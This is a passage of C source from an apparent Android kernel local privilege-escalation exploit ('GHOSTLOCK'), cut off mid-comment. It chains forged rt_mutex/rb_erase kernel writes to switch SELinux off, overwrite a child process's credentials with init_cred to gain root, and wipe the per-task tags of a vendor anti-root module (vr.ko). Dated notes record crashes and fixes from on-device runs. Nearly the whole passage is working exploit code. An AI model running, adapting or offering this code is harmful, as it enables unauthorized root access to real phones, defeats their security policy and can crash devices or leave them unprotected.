        pr_warning("current task leak failed; forged waiter keeps init_task\n");
      }
    }
  }

  /* Build the per-walk owner pool before the first write stage.
   * NOT here: the pool stores SLIDE_INIT_TASK, and since
   * runtime_struct_offsets.h redefines the symbol macros as
   * _RSO_IMAGE(off_*, fallback), that expression goes through
   * `active_offsets` -- which is still NULL until select_offsets() has run.
   * Built at this point it dereferenced NULL+0x18 and killed the process
   * before it printed anything (gl_dace98/99, 2026-09-30: five perf leaks,
   * then SIGSEGV).  It also needs p0_kernel_phys_load, which
   * init_p0_profile() sets from the same entry.  The call therefore lives
   * after init_p0_profile(), see "Build the per-walk owner pool" below. */

  /* Offline target-recognition check only: selects offsets, touches no kernel
   * state, writes no root script. Zero-risk way to confirm a new device port
   * before any write is attempted. */
  if (dry_run) {
    if (select_offsets() < 0) return 1;
    /* Read-only, like the rest of this path: /proc/slabinfo and
     * /sys/devices/system/cpu/possible only. Prints the reclaim geometry so
     * a new port can be checked before any write. */
    resolve_mm_slab_order();
    pr_success("dry-run: target recognised; no kernel writes attempted\n");
    return 0;
  }

  write_root_script();

  if (!active_offsets && select_offsets() < 0) return 1;

  /* Reclaim rehearsal: run the mm_struct spray, the leak, the free window and
   * the skb reclaim, then stop *before* the futex/PI route. Nothing writes to
   * the target, so this cannot take the device down; it only reports whether
   * the emptied slab actually reached the buddy (see diag_snap). */
  if (spray_only) {
    apply_iomem_cache();
    log_startup_context();
    init_p0_profile();
    gl_build_owner_pool();   /* needs active_offsets AND p0_kernel_phys_load */
    pin_to_core(CORE);
    /* Same payload arm and target as W1, so the geometry measured here is the
     * geometry the real write uses. W1 is a leaf (zero) write, so use arm 0. */
    pselect_child_node = 0;
    set_pselect_write_mode(data_addr(SELINUX_ENFORCING), 1);
    uintptr_t base = prepare_good_kernel_page();
    diag_snap("Z final");
    pr_success("spray-only: base=%016zx fake_lock=%016zx fake_w0=%016zx "
               "(no kernel write attempted)\n",
               (size_t)base, (size_t)fake_lock, (size_t)fake_w0);
    return base ? 0 : 1;
  }

  apply_iomem_cache();
  /* The shared witness page must exist BEFORE the W2 stage forks the victim:
   * the child (and the worker it forks once it is root) share it through the
   * fork, so it cannot be created lazily. */
  witness_init();
  log_startup_context();
  init_p0_profile();
  /* Per-walk owner pool.  It must be built HERE, not with the startup
   * boilerplate above: the pool stores SLIDE_INIT_TASK, and
   * runtime_struct_offsets.h redefines the symbol macros as
   * _RSO_IMAGE(off_*, fallback), so that expression walks `active_offsets`
   * (NULL until select_offsets()) and `p0_kernel_phys_load` (unset until
   * init_p0_profile()).  Built earlier it dereferenced NULL+0x18 and killed
   * the process before it printed anything -- five perf leaks, then silence,
   * which is what gl_dace98 and gl_dace99 did on their first hardware run. */
  gl_build_owner_pool();
  pin_to_core(CORE);
  pr_info("main thread running on cpu=%d\n", sched_getcpu());

  timer_reset();
  TIMER("exploit start");

  /* W1: disable SELinux before task discovery. untrusted_app may not be able
   * to read enforce while it is still enforcing, so attempt W1 regardless.
   *
   * GHOSTLOCK_SKIP_W1=1 jumps straight to W2.  Isolation result
   * (2026-09-29): with the payload AND the target both byte-identical to W1's
   * (target=SELinux flag via GHOSTLOCK_W2_TARGET=selinux) the W2 stage still
   * panics, so neither the payload nor the target is the variable -- the only
   * thing left is WHEN it runs.  W1 always fires ~300 ms into the process,
   * W2 always ~10 s in, after the child fork + perf_find_task + a second
   * spray.  Skipping W1 puts the cred write on the timing that is known to
   * work.  W2 needs no permissive state: it rewrites the child's cred
   * directly and there is no LSM hook on that path. */
  int selinux_ok = check_selinux_off();
  {
    const char *sw = getenv("GHOSTLOCK_SKIP_W1");
    if (sw && *sw && strcmp(sw, "0") != 0) {
      pr_warning("GHOSTLOCK_SKIP_W1=1 -> going straight to W2 "
                 "(SELinux left enforcing)\n");
      selinux_ok = 1;
    }
  }
  {
    /* GHOSTLOCK_FORCE_W1=1: run the W1 store even though the flag already reads
     * permissive.  Without it `--w1-only` on an already-exploited boot prints
     * "SELinux already permissive" and skips the stage entirely -- measured
     * 2026-09-30 from inside the Wear app, where it looked exactly like "W1
     * does not work in the untrusted_app domain".  It was never attempted.
     * Diagnostic only: with enforce already off the store changes nothing
     * observable, which is precisely why the stage has to be forced to run. */
    const char *fw = getenv("GHOSTLOCK_FORCE_W1");
    if (fw && *fw && strcmp(fw, "0") != 0) {
      pr_warning("GHOSTLOCK_FORCE_W1=1 -> running W1 although SELinux already "
                 "reads permissive\n");
      selinux_ok = 0;
    }
  }
  if (!selinux_ok) {
    if (!enforce_readable()) {
      pr_warning("SELinux enforce unreadable; assuming enforcing and running W1\n");
    }
    TIMER("pre-W1 drain");
    /* Diagnostic override.  GHOSTLOCK_W1_TARGET=<hex> points the stage at a
     * scratch address instead of the SELinux flag.  With a target nothing cares
     * about, the run survives, so a crash on the real target means the crash is
     * a *consequence of the store* rather than of the prio-chain walk; with the
     * scratch target the run also prints how far the walk got. */
    uintptr_t w1_target = data_addr(SELINUX_ENFORCING);
    {
      const char *e = getenv("GHOSTLOCK_W1_TARGET");
      if (e && *e) {
        uintptr_t t = (uintptr_t)strtoull(e, NULL, 16);
        if (t && in_direct_map(t)) {
          pr_warning("GHOSTLOCK_W1_TARGET override -> 0x%016zx "
                     "(NOT the SELinux flag)\n", t);
          w1_target = t;
        } else {
          pr_warning("GHOSTLOCK_W1_TARGET '%s' rejected: not a direct-map "
                     "address\n", e);
        }
      }
    }
    /* leaf = 0 is the child-node payload: value = base+0x100, a page address
     * whose little-endian byte 0 is 0x00.  The 64-bit store at the target
     * therefore writes 0x00 over selinux_state.enforcing (offset 0), 0x01
     * over checkreqprot (offset 1) and base's third byte over initialized
     * (offset 2, must be odd).  leaf = 1 selects the value-0 payload instead
     * and is only kept for A/B; it zeroes the target by construction.
     *
     * Upstream passes 0 here.  This tree had drifted to 1, which fed the
     * payload with value 0 and a pc of 0 -- the "parentless node" case that
     * leaves the waiters root pointing at the forged node and hangs the walk. */
    int w1_leaf = 0;
    {
      const char *e = getenv("GHOSTLOCK_W1_LEAF");
      if (e && *e && strcmp(e, "0") != 0) w1_leaf = 1;
    }
    pr_info("W1 payload: %s\n", w1_leaf ? "leaf (stores 0)"
                                        : "child-node (stores base+0x100)");
    selinux_ok = retry_write_stage(
        "W1: SELinux", w1_target, 1, 15, 100000,
        verify_selinux_stage, NULL, w1_leaf);
    if (!selinux_ok) {
      pr_warning("Write 1 failed\n");
      return 1;
    }
    TIMER("Write 1 complete");
  } else {
    pr_success("SELinux already permissive\n");
  }

  /* Minimal-sufficient stop: W1 is the only write this run performs, so the
   * privilege bypass can be demonstrated (e.g. reading a SELinux-denied node)
   * without ever reaching W2's cred overwrite or W3's seccomp clear. */
  if (w1_only) {
    pr_success("w1-only: stopping before W2/W3\n");
    hold_selinux_off(W1_HOLD_SAMPLES);
    return 0;
  }

  /* W2: overwrite the child credential via the task leaked by perf. */
  slab_drain();
  TIMER("pre-W2 drain");

  /* Arm the independent restore agent now: W1 has landed (enforce=0) and the
   * payload will publish su/glroot.sock shortly.  It runs as its own process so
   * a hang in verify_w2_stage cannot take the restore down with it. */
  {
    pid_t ra = fork();
    if (ra == 0) restore_agent();           /* never returns */
  }

  struct child_pipes pipes;
  struct w2_stage_context w2_context = { .pipes = &pipes };
  pid_t child = -1;
  uintptr_t child_task = 0;
  int child_alive = 1;
  int seccomp_ok = 0;
  int ever_rooted = 0;
  pid_t parked_child = -1;
  int parked_cmd_w = -1;

  /* W2+W3 as a retryable chain: a missed W3 write or probe can kill the
   * child, so respawn and redo. */
  for (int round = 1; round <= 3; round++) {
    if (round > 1) {
      pr_warning("W3 chain retry %d/3: parking rooted child\n", round);
      if (child > 0 && child_alive) {
        write(pipes.cmd_w, "P", 1);
        usleep(50000);
        parked_child = child;
        parked_cmd_w = pipes.cmd_w;
      } else {
        close(pipes.cmd_w);
      }
      close(pipes.uid_r);
      child_alive = 1;
      seccomp_ok = 0;
    }

    child = spawn_victim(&pipes, &child_task);
    if (child < 0) {
      pr_warning("fork failed\n");
      return 1;
    }
    TIMER("perf_find_task done");

    if (!child_task) {
      /* nothing rooted yet; safe to kill and burn a round */
      pr_warning("perf leak did not reproduce; retrying next round\n");
      kill(-child, SIGKILL);
      waitpid(child, NULL, 0);

      child_alive = 0;
      /* pipes are closed by the round>1 block; closing here too would
       * double-close the same fds. */
      continue;

    }

    /* Sanity check on the leaked child task (added 2026-10-01, after the
     * 15:2x session on this unit).
     *
     * That run leaked 0xffffff80031c9210 as the child's task_struct -- an
     * address INSIDE the kernel image region: init_task sits at
     * 0xffffff8002bc26c0 and init_cred at 0xffffff8002b7cab8, so the image's
     * linear alias spans 0xffffff8002..-0xffffff8004.. .  Every genuine
     * dynamically-allocated task_struct on this unit comes from the
     * task_struct slab far above it (observed 0xffffff8036..-0xffffff8046..).
     *
     * Feeding a garbage address to W2 makes it store init_cred into whatever
     * lives at child_task+cred_off -- a benign no-op (that run's comm probe
     * came back unchanged, child uid stayed 2000) or corrupting kernel data
     * (the 15:00 panic and the ~15:30 freeze).  So gate it here: a real task
     * sits well above the static image; reject anything within 128 MiB of
     * init_task's linear alias and retry with a fresh child. */
    uintptr_t init_task_lin = data_addr(INIT_TASK);
    /* 512 MiB.  Thresholds measured on this unit (offsets above init_task's
     * linear alias):
     *   BOGUS 0xffffff801a782400 -> +398 MB  (inside the image mapping)
     *   REAL  0xffffff802e82c800 -> +733 MB
     *   REAL  0xffffff8039692400 -> +916 MB
     *   REAL  0xffffff804239ec00 / 0xffffff8048228000 / 0xffffff8064f2a400
     * The first gate (128 MiB) let the +398 MB bogus leak through (-> W2 wrote
     * init_cred to a bad address -> panic); the second (1 GiB) rejected the
     * genuine +916 MB one (2026-10-02 21:2x, the run that finally survived W1).
     * 512 MiB sits between the two populations.
     *
     * NOTE: this is still a *static* heuristic and it is the wrong KIND of
     * check -- the right fix is a content check (fire a shot at
     * child_task+COMM_OFF and read /proc/<pid>/comm back; only a changed comm
     * proves the address is really this child's task_struct).  Keep this until
     * that lands. */
    if (child_task < init_task_lin ||
        child_task - init_task_lin < 0x20000000UL) {
      /* pr_error is FATAL in this tool -- every one of its four macro
       * variants ends in exit(-1) (see kernelsnitch/utils.h).  Using it on a
       * path that is supposed to RECOVER therefore aborts the process and
       * leaves the retry below as dead code.  Measured 2026-10-02 21:4x
       * (gl149): fire5.log ended on this exact line, no "W3 chain retry 2/3"
       * was ever printed, and the process was gone -- while W1 had already
       * landed (enforce=0) and the child was never killed.
       * Any recoverable path must use the non-fatal pr_warning. */
      pr_warning("child_task=0x%016zx is inside/near the kernel image "
                 "(init_task linear=0x%016zx); the perf leak is garbage -- "
                 "refusing to point W2 at it, retrying with a fresh child\n",
                 (size_t)child_task, (size_t)init_task_lin);
      kill(-child, SIGKILL);
      waitpid(child, NULL, 0);
      child_alive = 0;
      /* Do NOT close the pipes here: the round>1 block closes cmd_w (when the
       * child is gone) and uid_r exactly once.  Closing here as well would
       * double-close the same fds. */
      continue;
    }

    pr_info("child_pid=%d child_task=0x%016zx\n", child, child_task);
    g_child_task = child_task;
    #ifdef VR_TAG_A_OFF
  /* ------------------------------------------------------------------
   * vivo vr.ko anti-root per-task bypass (ported from root.c)
   * ------------------------------------------------------------------
   * vr.ko tags every app-origin task at fork/clone time. When the task
   * later holds euid 0, the sys_exit tracepoint probe kills it. We must
   * strip the tag BEFORE W2 verify runs the child's getuid().
   *
   * This exploit primitive is 64-bit granular, so:
   *   – task+0x00 (thread_info.flags) covers tag A at +0x06 and also
   *     clears the VR_SYSCALL_TP_FLAG bit (0x400). This takes the task
   *     off the sys_exit slow-path immediately.
   *   – tag B is at +0x2c. We align down to 8 bytes (0x28) and zero the
   *     whole word. VERIFY ON-DEVICE that zeroing bytes 0x28-0x2f is
   *     safe on your 6.1.145 kernel; if not, comment out the tagB write.
   * ------------------------------------------------------------------ */
  {
    static int vr_needed = -1;
    if (vr_needed < 0) {
      vr_needed = 1; /* /proc/modules unreadable: assume loaded */
      FILE *m = fopen("/proc/modules", "r");
      if (m) {
        char mod[256];
        vr_needed = 0;
        while (fgets(mod, sizeof(mod), m))
          if (!strncasecmp(mod, "vr", 2) && (mod[2] == ' ' || mod[2] == '_'))
            { vr_needed = 1; break; }
        fclose(m);
      }
      pr_info("vr.ko %s\n", vr_needed ? "loaded; clearing tags"
                                      : "not loaded; skipping tag clear");
    }

    int vr_ok = 1;
    if (vr_needed) {
      /* 1) Clear thread_info.flags word (covers tag A + tracepoint bit) */
      vr_ok &= do_one_write(child_task + TASK_THREAD_INFO_FLAGS_OFF,
                            "VR: flags+tagA", 1, 1);

      /* 2) Clear tag B (64-bit aligned down). Belt-and-suspenders. */
      if (vr_ok) {
        uintptr_t tagb_align = (child_task + VR_TAG_B_OFF) & ~7ULL;
        vr_ok &= do_one_write(tagb_align, "VR: tagB", 1, 1);
      }

      if (vr_ok) {
        pr_success("VR.ko per-task tags cleared\n");
      } else {
        pr_warning("VR.ko tag clear failed; child may be killed during W2 verify\n");
      }
    }
  }
#endif

    pselect_child_node = 1;

    /* Target isolation.  The payload is now byte-identical to the proven W1
     * write (same mode, same value=base+0x100) and the stamp demonstrably
     * lands (probe gives x27=0xdead0013), yet this stage still panics while
     * W1 never does -- so the only remaining variable is the target address
     * itself.  These overrides let each hypothesis be tested in one run:
     *   GHOSTLOCK_W2_TARGET=selinux     -> the SELinux flag W1 writes (control)
     *   GHOSTLOCK_W2_TARGET=slaboff:OFF -> leaked task_struct + OFF, i.e. a
     *                                      slab address of the same class as
     *                                      child_task
     *   GHOSTLOCK_W2_TARGET=<hex>       -> an absolute direct-map address */
    uintptr_t w2_target = child_task + TASK_CRED_OFF;
    {
      const char *e = getenv("GHOSTLOCK_W2_TARGET");
      if (e && *e) {
        if (strcmp(e, "selinux") == 0) {
          w2_target = data_addr(SELINUX_ENFORCING);
        } else if (strcmp(e, "realcred") == 0) {
          /* getuid()/capable() go through the task's *other* cred pointer.
           * Proof (2026-09-29): a store of init_cred into task+0x798 (cred)
           * left the child's uid at 2000, while the identical store into
           * task+0x7A8 (comm) showed up verbatim in /proc/<pid>/comm -- so
           * the primitive works and the field was simply the wrong one. */
          w2_target = child_task + TASK_REAL_CRED_OFF;
        } else if (strcmp(e, "bothcred") == 0) {
          w2_target = child_task + TASK_REAL_CRED_OFF;
        } else if (strncmp(e, "off:", 4) == 0) {
          /* child_task + <hex>.  The comm field (0x7A8..0x7B7) is the only
           * slab region that is readable from userspace, so scanning inside
           * it separates "the offset decides" from "the *content* at the
           * target decides" -- 0x7A8 and 0x7B0 are 8 bytes apart (same
           * page, same alignment) but 0x7A8 holds "ghostl" while cred
           * (0x798) holds a kernel pointer. */
          w2_target = child_task + (uintptr_t)strtoull(e + 4, NULL, 16);
        } else if (strcmp(e, "swapcred") == 0) {
          /* ROLE-SWAPPED W2, from the kernel disassembly.
           * rb_erase() arm A (rb_right == 0) does:
           *     parent = rb_parent_color & ~3          (= value & ~3)
           *     *( parent+8 or parent+0x10 ) = node->rb_left   (= target)
           * so the effective primitive is  *(value + 8) = target,
           * the *opposite* of what util.c assumes.
           * To land  *(child+0x798) = init_cred  we therefore pass the
           * ADDRESS-8 in fake_right and the DATA in pselect_custom_target. */
          w2_target = data_addr(g_init_cred_image);
          g_fake_right_override = child_task + TASK_REAL_CRED_OFF - 8;
          pr_warning("swapcred: data=init_cred addr=0x%016zx (writes 0x%016zx)\n",
                     (size_t)g_fake_right_override,
                     (size_t)(g_fake_right_override + 8));
        } else if (strcmp(e, "swapcred8") == 0) {
          /* ROLE-SWAPPED W2 aimed at task->cred (0x798) instead of
           * task->real_cred (0x790).  Why a second variant is warranted:
           * getuid() and every permission check read current->cred, and the
           * 2026-10-01 AFU runs showed the normal arrangement leaves the
           * child uid at 0xffffff80 while the same code roots the child at
           * BFU -- a content-conditional landing difference we cannot probe
           * from userspace.  swapcred (above) only ever fixes real_cred, so
           * even a perfect store there cannot make getuid() read 0; this
           * variant stores init_cred into cred directly, and pairing it with
           * GHOSTLOCK_W2_SECOND=realcred then lets the SECOND write (normal
           * arrangement) land on 0x790, because its content condition reads
           * *(0x798) = init_cred != 0.  One run can therefore swap BOTH
           * halves of the cred pair.  Same danger analysis as swapcred: the
           * store is unconditional-on-content only; the target stays inside
           * the child's task_struct. */
          w2_target = data_addr(g_init_cred_image);
          g_fake_right_override = child_task + TASK_CRED_OFF - 8;
          pr_warning("swapcred8: data=init_cred addr=0x%016zx (writes 0x%016zx = task->cred)\n",
                     (size_t)g_fake_right_override,
                     (size_t)(g_fake_right_override + 8));
        } else if (strcmp(e, "comm") == 0) {
          /* task->comm is a slab field AND is readable from userspace via
           * /proc/<pid>/comm, which makes it the only way to tell apart
           *   (a) the store never reaches slab memory, from
           *   (b) child_task points at the wrong task.
           * A store of value=b8 ca b7 02 80 ff ff ff shows up verbatim in
           * /proc/<child_pid>/comm (`od -tx1`), so both questions are
           * answered by one run. */
          w2_target = child_task + TASK_COMM_OFF;
        } else if (strncmp(e, "slaboff:", 8) == 0 && g_leaked_current) {
          w2_target = g_leaked_current +
                      (uintptr_t)strtoull(e + 8, NULL, 16);
        } else {
          uintptr_t t = (uintptr_t)strtoull(e, NULL, 16);
          if (t && in_direct_map(t)) w2_target = t;
        }
        pr_warning("GHOSTLOCK_W2_TARGET override -> 0x%016zx "
                   "(NOT the child's cred)\n", (size_t)w2_target);
      }
    }

    /* Diagnostic: /proc/<child_pid>/comm is the only slab field in
     * task_struct that userspace can read back, and because comm (0x7A8)
     * sits exactly 0x10 above cred (0x798) it also tells us WHICH SIDE the
     * rb_erase store picked: target, or target+0x10.  Printing it here keeps
     * the read on the parent side, where the pid is known for certain. */
    if (child > 0) {
      char cpath[64];
      snprintf(cpath, sizeof cpath, "/proc/%d/comm", (int)child);
      int cfd = open(cpath, O_RDONLY);
      if (cfd >= 0) {
        char cbuf[64];
        ssize_t cn = read(cfd, cbuf, sizeof cbuf - 1);
        close(cfd);
        if (cn > 0) {
          char hex[3 * 64 + 1];
          int o = 0;
          for (ssize_t i = 0; i < cn && o < (int)sizeof(hex) - 4; i++)
            o += snprintf(hex + o, sizeof(hex) - o, "%02x ", (unsigned char)cbuf[i]);
          pr_info("child comm after W2 route: [ %s]\n", hex);
        } else {
          pr_warning("child comm unreadable (n=%zd)\n", cn);
        }
      } else {
        pr_warning("open %s failed errno=%d\n", cpath, errno);
      }
    }
    int w2_mode = 2;
    {
      const char *me = getenv("GHOSTLOCK_W2_MODE");
      if (me && *me) {
        int v = (int)strtol(me, NULL, 0);
        if (v >= 1 && v <= 2) w2_mode = v;
      }
      pr_warning("W2 mode=%d (1 = value is our page, 2 = value is live init_cred)\n", w2_mode);
    }
    /* W2 takes SLOT 1: W1 has just consumed slot 0 (its walk rewrites that
     * lock's rb_node/rb_leftmost and erases the entry), so the cred write gets
     * its own lock/waiter/task triple -- and, with GHOSTLOCK_TASK_LEAK=1, its
     * own owner task, because adjust_prio_chain also rewrites the OWNER's PI
     * tree (walk 1 would otherwise leave a dangling waiter there and walk 2
     * dies at rt_mutex_adjust_prio_chain+0xfa8).
     * This is the ordering that matters more than anything else: W1 turns the
     * policy off while the child is still unprivileged, then the cred swap
     * lands, so the rooted child wakes up PERMISSIVE and can actually use its
     * uid 0 (measured: without it the payload reports root=true but enforce
     * write, file creation, socket bind and exec all denied). */
    /* W2 gets a FRESH page (do_one_write prepares one per stage), so it uses
     * slot 0 for the first shot and slot 1 for GHOSTLOCK_W2_SECOND -- the same
     * layout the standalone two-shot proved out.
     * Its OWNERS must avoid the task W1 just boosted, and which task that is
     * depends on the domain: in the shell domain W1 used a leaked running task,
     * so (init_task, child) is fine, but from an app perf_event_open is denied
     * until W1 has run, so W1's owner IS init_task.  Asking for init_task again
     * here is exactly what produced the rt_mutex_adjust_prio_chain+0xfa8 crash
     * (2026-09-30, chain run from the Wear app).  The pool rebuilt immediately
     * after W1 knows the difference: with two or more fresh tasks in it, use
     * those and leave init_task alone. */
    /* Build the pool HERE, not with the startup boilerplate.
     *
     * Whether W1's owner was a leaked task or init_task is what decides which
     * owners W2 may use, and the pre-W1 build cannot tell: in the untrusted_app
     * domain perf_event_open is denied with EACCES until W1 has turned the
     * policy off, so the pre-W1 pool is empty, the leak falls back to
     * init_task, W1 dirties init_task's PI tree, and W2 -- which used to ask
     * for init_task as slot 0 -- died at rt_mutex_adjust_prio_chain+0xfa8
     * dereferencing W1's stale waiter.  Measured 2026-09-30, chain run from the
     * Wear app at BFU: crash at 423 s uptime, comm "gl", pc exactly +0xfa8.
     * Building it here also covers the skip-W1 path (GHOSTLOCK_SKIP_W1, or a
     * boot that is already permissive), where no earlier stage ran at all. */
    gl_build_owner_pool();
    if (g_owner_count >= 2) {
      /* Clear any earlier explicit override: set_route_owners() wins over the
       * pool for the REST OF THE RUN (util.c: `if (g_route_owner[0])` comes
       * first), so a single moment with a small pool would pin every later stage
       * -- W2b, W3 -- onto the same two owners, i.e. repeated walks through
       * already-dirtied PI trees (the +0xfa8/+0x1b0 family). */
      set_route_owners(0, 0);
      pr_info("W2 owners: %d fresh tasks from the pool\n", g_owner_count);
    } else {
      set_route_owners((uintptr_t)SLIDE_INIT_TASK,
                       g_child_task ? g_child_task : (uintptr_t)SLIDE_INIT_TASK);
    }
    /* GHOSTLOCK_SKIP_POST_W2=1 -- STOP WRITING THE MOMENT W2'S STORE LANDS.
     *
     * Measured 2026-10-12 01:4x (gl233, LOCK_MM + WITNESS_GATE=0 + MAX_ATTEMPTS=1):
     * W2's cred store LANDED (the child forked its kpageflags worker, i.e. it was
     * already inside child_root_payload()), and then the very NEXT walk -- W2b's
     * init_cred+8 repair -- took the box down from the consumer's
     * sched_setattr:
     *     queued_spin_lock_slowpath <- try_to_wake_up <- rt_mutex_adjust_prio_chain
     *     <- rt_mutex_adjust_pi <- __sched_setscheduler
     * Every walk after the first one that roots the child is pure risk: it can
     * only add collateral, and the child is already publishing the channel.  So
     * this switch (off by default) skips both the W2b repairs and the
     * GHOSTLOCK_W2_SECOND shot, leaving the child to finish. */
    int skip_post_w2 = 0;
    {
      const char *s = getenv("GHOSTLOCK_SKIP_POST_W2");
      if (s && *s && strcmp(s, "0") != 0) skip_post_w2 = 1;
    }
    g_w2_second_scope = skip_post_w2 ? 0 : 1;
    /* Let the verifier read the child's caps, which is the parent-side verdict
     * on the cred store (the child stops answering the uid pipe once rooted). */
    g_verify_child_pid = child;
    int got_root = retry_write_stage(
        "W2: cred", w2_target, w2_mode, 15, 100000,
        verify_w2_stage, &w2_context, 0);
    g_verify_child_pid = -1;
    g_w2_second_scope = 0;
    /* What the parent knows without asking anybody: did the cred store land?
     * (retry_write_stage() clears then sets g_last_write_routed per write.) */
    int cred_landed = g_last_write_routed;
    /* W2b: repair the cred swap's collateral -- RIGHT HERE, not after the stage.
     *
     * The cred swap leaves a collateral store inside the GLOBAL init_cred (the
     * pi_tree arm relinks through parent=init_cred, landing `target` at
     * init_cred+8).  Since the child's new cred IS init_cred, the child inherits
     * a garbage gid: measured 2026-10-04 22:17 as
     *     payload could not normalise creds: uid=0 gid=967350680
     * (0x39A1B298 = the low half of the target pointer) -- and that is what
     * breaks the root channel the stage sets up a moment later ("NO root channel
     * reachable" in every run).  Doing the repair at the END of the W2 stage is
     * too late: the child forks its channel listener before the stage returns.
     * Upstream solves the same race by PRE-BUILDING the repair page
     * (w2_fast_repair_prebuild -> stash_prebuilt_page) and activating it the
     * instant the cred write lands; we cannot reuse that page machinery here, so
     * the repair simply runs first, right after the cred pair is written and
     * before anything else touches the child. */
    /* SYNTHETIC-CRED (GHOSTLOCK_SYNTH_CRED=1): W2 installed OUR cred, so the
     * rb_erase collateral lands inside our own page -- there is no init_cred
     * head to repair.  Skip the whole W2b stage (two fewer blind writes). */
    const char *synth_e = getenv("GHOSTLOCK_SYNTH_CRED");
    int synth_cred_on = synth_e && *synth_e && strcmp(synth_e, "0") != 0;
    /* GHOSTLOCK_SKIP_W2B=1 -- skip ONLY the two init_cred repairs.
     *
     * GHOSTLOCK_SKIP_POST_W2 stops every store after W2, which also kills the
     * second (real_cred) half the child's pair-wait needs.  This is the finer
     * knob: keep both halves of the pair, drop the two repair walks.
     * Measured 2026-10-12 (gl233/234): once W2 roots the child, the NEXT walk
     * is what panics -- so the number of walks after W2 is the variable that
     * matters.  Off by default. */
    int skip_w2b = 0;
    {
      const char *s = getenv("GHOSTLOCK_SKIP_W2B");
      if (s && *s && strcmp(s, "0") != 0) skip_w2b = 1;
    }
    if (cred_landed && !synth_cred_on && !skip_post_w2 && !skip_w2b) {
      gl_build_owner_pool();
      uintptr_t rep = data_addr(g_init_cred_image) + 8;
      pr_info("W2b: repairing init_cred+8 (the cred swap's collateral)\n");
      /* MUST go through retry_write_stage, not a bare do_one_write.
       *
       * Measured 2026-10-06 14:5x (bench-2026-10-06_144005_hunt/attempt-3):
       * the single-shot form prepared ONE page, the witness gate read it as
       *   witness[W2b: repair init_cred+8]: page ... -> MISS(buddy)
       *   page ... is NOT ours -- REFUSING to ignite on it
       * and the repair was silently abandoned -- "W2b repair routed=0".
       *
       * An unrepaired init_cred+8 is not cosmetic.  The collateral store lands
       * `target` at init_cred+8, the child's new cred IS init_cred, so the
       * child inherits a garbage gid (measured: uid=0 gid=967350680 == the low
       * half of the target pointer).  The root channel then never comes up
       * ("NO root channel reachable"), the baked-in restore agent times out and
       * the device is left PERMISSIVE -- audit flood, system_server watchdog,
       * permanently unlabeled inodes.
       *
       * Every other stage (W1 / W2 cred / W3) already gets 15 respray attempts,
       * because "a reclaim that missed looks exactly like one that hit ...
       * every miss is therefore fatal".  The repair was the one stage with a
       * single ticket.  (It is also the ONLY stage that can rescue the device
       * from permissive, so a silent miss costs the most here.)
       *
       * NOTE: with verify == NULL the return value is optimistic -- see
       * stage_verify_ok(), which returns 1 for a NULL verifier -- so report
       * g_last_write_routed, which do_one_write() only sets on a real route. */
      retry_write_stage("W2b: repair init_cred+8", rep, 1, 15, 100000,
                        NULL, NULL, 1);
      pr_info("W2b repair routed=%d\n", g_last_write_routed);
      /* ALSO repair init_cred+4 (uid) -- round140, upstream-aligned.
       *
       * The collateral store lands 8 bytes on the head word of the cred it swaps
       * in (init_cred), so the installed uid reads back as the pointer high half
       * (measured 2026-10-10 app route: child getuid()=0xFFFFFF80).  The port used
       * to fix the uid only via userspace setresuid(), i.e. commit_creds(), which
       * requires the real_cred half to have landed too -- and that is exactly the
       * half that MISSES in the app domain (round140).  Zeroing init_cred+4 here
       * makes getuid() read 0 directly, so the child needs no commit at all (it
       * takes the early-out in the pair-wait and skips normalisation).  This is
       * the upstream shape: repair in the kernel, never commit.  The leaf(0)
       * store writes 8 bytes, so +4 also re-zeroes gid (+8) -- harmless. */
      {
        uintptr_t rep_uid = data_addr(g_init_cred_image) + 4;
        gl_build_owner_pool();
        if (g_owner_count >= 1) set_route_owners(0, 0);
        pr_info("W2b: repairing init_cred+4 (the cred swap's uid collateral)\n");
        retry_write_stage("W2b: repair init_cred+4", rep_uid, 1, 15, 100000,
                          NULL, NULL, 1);
        pr_info("W2b uid repair routed=%d\n", g_last_write_routed);
      }
    }
    const char *fs = getenv("GHOSTLOCK_W2_SECOND_FRESH");
    int fresh_second = fs && *fs && strcmp(fs, "0") != 0;
    /* FRESH-PAGE SECOND SHOT -- GHOSTLOCK_W2_SECOND_FRESH=1.
     *
     * The same-page reuse path (GHOSTLOCK_W2_SECOND=realcred, inside
     * do_one_write) loses its consumer entirely on this device: measured
     * 2026-10-03 02:2x, route slot=1 armed correctly, shape A correct
     * ({pc=target-8, right=init_cred, left=0}), yet
     *   mcast route seq=1..8 prev_ret=-1 prev_errno=99 calls=0 success=0
     *   mcast route done=0 calls=0 success=0 step=55
     * i.e. the consumer op never ran -- so the second shot failed 6/6 while
     * W1 and W2-cred landed 6/6 with the same binary.  That is a deterministic
     * machine-level failure of the reuse path, not a reclaim lottery, so the
     * second shot is run here as its OWN stage: retry_write_stage() ->
     * do_one_write() prepares a fresh page (exactly how W1, W2-cred and W3 all
     * run), which gives it an independent ticket instead of depending on the
     * first shot's page still being ours.
     *
     * The cred pair must still close for the payload to commit (kernel
     * cred.c:459 BUG_ON(task->cred != old)), which is why both halves are
     * written; this only changes WHERE the second store comes from. */
    if ((got_root || cred_landed) && g_child_task && !skip_post_w2) {
      if (!got_root)
        pr_warning("W2 verify got no answer (the child is already inside the "
                   "payload, so it no longer services the uid pipe) but the cred "
                   "store DID land (routed=1) -- running the second shot anyway: "
                   "closing the pair is the only thing that lets that child "
                   "commit credentials\n");
      if (fresh_second) {
        /* Rebuild the owner pool for THIS stage, exactly as W2-cred does.
         * Without it the stage falls back to init_task as slot-0 owner, and
         * that is the documented +0xfa8 crash: measured 2026-10-03 02:4x, the
         * second stage prepared and stored, then died at
         *   pc : rt_mutex_adjust_prio_chain+0xfa8
         *   Unable to handle kernel paging request at 0fde0000a151002c
         * i.e. the PI walk chased W1/W2-cred's stale waiter through
         * init_task's tree (same signature the port hit on 2026-09-30 when
         * init_task was used as an owner). */
        gl_build_owner_pool();
        if (g_owner_count >= 2) {
          set_route_owners(0, 0);
          pr_info("W2 second owners: %d fresh tasks from the pool\n", g_owner_count);
        }
        else {
          /* NOT init_task.
           *
           * This fallback used to put SLIDE_INIT_TASK in slot 0, and init_task as
           * a walk OWNER is the documented crash: util.c's OWNER POOL note says
           * it is a static structure that has never been scheduled, so the wake
           * it receives perturbs the scheduler and its PI tree carries none of
           * our waiters.
           *
           * Measured on the real substrate 2026-10-13 (owner diag, boot before
           * 15:48): this branch FIRES on every run.  The W2 real_cred stage
           * rebuilds the pool and the rebuild comes back DEGENERATE -- all seven
           * slots were the same leaked address, dedup dropped 6, count=1 -- so
